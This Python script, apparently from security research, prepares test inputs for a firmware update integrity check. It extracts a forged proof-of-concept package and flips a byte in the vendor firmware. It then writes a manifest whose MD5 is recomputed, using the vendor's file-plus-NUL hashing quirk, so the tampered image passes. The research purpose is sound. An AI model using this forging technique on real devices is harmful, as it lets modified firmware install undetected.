#!/usr/bin/env python3
"""md5test_prep.py <vendor_files_dir> <poc.tar.gz> <out_dir> — inputs for md5check.sh.

  <out>/poc/          inner tar of the forged package (only rc.start differs from the vendor one)
  <out>/tampered/     copy of the vendor files with ONE byte of `firmware` flipped
  <out>/attacker_manifest.xml
                      vendor manifest with the md5 attribute of `firmware` replaced by the hash of the
                      tampered file (the vendor's load_get_file_md5 hashes len+1 bytes: file + NUL)
"""
import gzip, hashlib, io, pathlib, shutil, sys, tarfile

vendor, poc, out = map(pathlib.Path, sys.argv[1:4])
shutil.rmtree(out, ignore_errors=True)
out.mkdir(parents=True)
blob = poc.read_bytes()
ldf = tarfile.open(fileobj=io.BytesIO(blob), mode='r:gz').extractfile('snrpkgark.ldf').read()
inner = tarfile.open(fileobj=io.BytesIO(gzip.decompress(ldf[0x30:])), mode='r:')
inner.extractall(out / 'poc', filter='data')
shutil.copytree(vendor, out / 'tampered')
fw = out / 'tampered/firmware'
raw = bytearray(fw.read_bytes())
raw[len(raw) // 2] ^= 0x01
fw.write_bytes(bytes(raw))
digest = hashlib.md5(bytes(raw) + b'\0').hexdigest().upper()
xml = (vendor / 'package').read_text()
old = 'md5="5500C099D6A623A5D104209CAA6BC807"'
assert xml.count(old) == 1
(out / 'attacker_manifest.xml').write_text(xml.replace(old, 'md5="%s"' % digest))
print('tampered firmware sha256 %s, md5(file+NUL)=%s' % (hashlib.sha256(bytes(raw)).hexdigest(), digest))
